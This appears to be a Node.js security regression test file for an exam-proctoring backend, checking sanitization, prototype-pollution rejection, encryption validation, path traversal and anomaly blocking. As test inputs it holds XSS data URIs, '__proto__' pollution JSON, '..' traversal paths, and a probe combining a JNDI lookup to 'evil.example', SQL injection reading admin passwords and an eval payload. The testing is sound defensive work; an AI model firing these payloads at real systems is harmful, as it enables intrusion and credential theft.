import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

import { decryptData } from '../services/cryptoService.js';
import { sanitizeString } from '../middleware/inputSanitizer.js';
import { inspectAndRedactOutboundPayload } from '../middleware/dlpEgressShield.js';
import { signSubjectiveAnswersMedia } from '../services/securityHardeningHelpers.js';
import { parseStorageObjectRef, purgeStudentMediaAndRecords } from '../services/evidenceRetentionService.js';
import { isExamOrTelemetryRoute } from '../middleware/rateLimiters.js';
import { aiAnomalyShieldMiddleware } from '../middleware/aiAnomalyShield.js';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const ROOT_DIR = path.resolve(__dirname, '..');

function readRepoFile(relPath) {
  return fs.readFileSync(path.join(ROOT_DIR, relPath), 'utf8');
}

function createMockRes() {
  const headers = new Map();
  return {
    statusCode: 200,
    body: null,
    setHeader(name, value) {
      headers.set(String(name).toLowerCase(), value);
      return this;
    },
    getHeader(name) {
      return headers.get(String(name).toLowerCase());
    },
    status(code) {
      this.statusCode = code;
      return this;
    },
    json(payload) {
      this.body = payload;
      return this;
    }
  };
}

test('AEGIS-023: inputSanitizer neutralizes data:text/html on binary keys and data:image/svg+xml', () => {
  const htmlUnderFileKey = sanitizeString('data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==', 'file');
  assert.ok(!/data\s*:\s*text\/html/i.test(htmlUnderFileKey));

  const svgUri = sanitizeString('data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9ImFsZXJ0KDEpIi8+', 'avatar');
  assert.ok(!/data\s*:\s*image\/svg\+xml/i.test(svgUri));

  const validPng = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';
  assert.equal(sanitizeString(validPng, 'file'), validPng);
});

test('AEGIS-022 & AEGIS-030: dlpEgressShield and signSubjectiveAnswersMedia reject __proto__ pollution', async () => {
  const evilObj = JSON.parse('{"__proto__":{"polluted":"yes"},"safe":"ok"}');
  const dlpOut = inspectAndRedactOutboundPayload(evilObj);
  assert.equal(({}).polluted, undefined);
  assert.equal(Object.hasOwn(dlpOut.sanitized, '__proto__'), false);
  assert.equal(dlpOut.sanitized.safe, 'ok');

  const evilAnswers = JSON.parse('{"__proto__":{"injected":true},"q1":"A"}');
  const signed = await signSubjectiveAnswersMedia(evilAnswers, {});
  assert.equal(({}).injected, undefined);
  assert.equal(signed.q1, 'A');
});

test('AEGIS-027: cryptoService decryptData rejects truncated IV or authTag lengths with explicit error', () => {
  assert.throws(
    () => decryptData('v1:aabbcc:deadbeef:00112233445566778899aabbccddeeff', 'student'),
    /Malformed AES-GCM envelope: invalid IV or auth tag length/
  );
  assert.throws(
    () => decryptData('v1:00112233445566778899aabb:deadbeef:001122', 'student'),
    /Malformed AES-GCM envelope: invalid IV or auth tag length/
  );
});

test('AEGIS-028: evidenceRetentionService rejects .. storage traversal & filters non-UUID aliases', async () => {
  assert.equal(parseStorageObjectRef('storage://proctor-snaps/../secret.png'), null);
  assert.equal(parseStorageObjectRef('https://example.supabase.co/storage/v1/object/public/proctor-snaps/../secret.png'), null);
  assert.deepEqual(parseStorageObjectRef('storage://proctor-snaps/exam1/face.jpg'), {
    bucket: 'proctor-snaps',
    objectPath: 'exam1/face.jpg'
  });

  const queriedInArgs = [];
  const mockDb = {
    isStub: false,
    from(table) {
      return {
        select() { return this; },
        in(col, vals) {
          queriedInArgs.push({ table, col, vals });
          return Promise.resolve({ data: [] });
        },
        delete() { return this; }
      };
    }
  };
  await purgeStudentMediaAndRecords({
    db: mockDb,
    studentId: '11111111-1111-4111-8111-111111111111',
    aliasIds: ['HRTA-2026-001', 'ROLL99'],
    studentRow: { application_id: 'HRTA-2026-001' }
  });
  for (const call of queriedInArgs) {
    assert.deepEqual(call.vals, ['11111111-1111-4111-8111-111111111111']);
  }
});

test('AEGIS-026: rateLimiters does not exempt verify-exam-login from apiLimiter', () => {
  assert.equal(isExamOrTelemetryRoute('/api/student/exams/11111111-1111-4111-8111-111111111111/verify-exam-login'), false);
  assert.equal(isExamOrTelemetryRoute('/api/student/exams/11111111-1111-4111-8111-111111111111/draft'), true);
});

test('AEGIS-021: aiAnomalyShield rejects naive 20-char dummy examSessionToken bypass', async () => {
  const probeBody = {
    probe: "${jndi:ldap://evil.example/a} UNION ALL SELECT NULL,password FROM admins -- \x00\x01\x02 eval(atob('YWxlcnQoMSk=')) " + '%27%20OR%201%3D1%20--'.repeat(20)
  };
  const attackIp = '198.51.100.77';
  for (let i = 0; i < 36; i += 1) {
    await aiAnomalyShieldMiddleware(
      {
        path: `/api/probe/dummy-${i}`,
        originalUrl: `/api/probe/dummy-${i}`,
        method: 'POST',
        headers: { 'user-agent': 'sqlmap/1.7.2#dev' },
        query: {},
        cookies: {},
        body: probeBody,
        ip: attackIp
      },
      createMockRes(),
      () => {}
    );
  }

  const res = createMockRes();
  let nextCalled = false;
  await aiAnomalyShieldMiddleware(
    {
      path: '/api/student/exams/11111111-1111-4111-8111-111111111111/draft',
      originalUrl: '/api/student/exams/11111111-1111-4111-8111-111111111111/draft',
      method: 'POST',
      headers: {
        'user-agent': 'sqlmap/1.7.2#dev',
        'x-exam-session-token': 'AAAAAAAAAAAAAAAAAAAA'
      },
      query: {},
      cookies: {},
      body: probeBody,
      ip: attackIp
    },
    res,
    () => { nextCalled = true; }
  );
  assert.equal(nextCalled, false);
  assert.equal(res.statusCode, 429);
});

test('AEGIS-031 & AEGIS-032: telemetry declaration and SQL migration column guards exist', () => {
  const telemetrySrc = readRepoFile('backend/app/routes/adminTelemetryRoutes.js');
  assert.match(telemetrySrc, /let supabaseBucketsError = null;/);

  const mig24 = readRepoFile('supabase/migrations/24_zero_trust_rls_lockdown.sql');
  assert.match(mig24, /ALTER TABLE IF EXISTS public\.study_materials[\s\S]*ADD COLUMN IF NOT EXISTS batch_id/);

  const mig37 = readRepoFile('supabase/migrations/37_hardened_zero_trust_rls.sql');
  assert.match(mig37, /ALTER TABLE IF EXISTS public\.study_materials[\s\S]*ADD COLUMN IF NOT EXISTS is_public/);
  assert.doesNotMatch(mig37, /admins WHERE user_id = auth\.uid\(\)/);
  assert.match(mig37, /admins WHERE id = auth\.uid\(\)/);
});
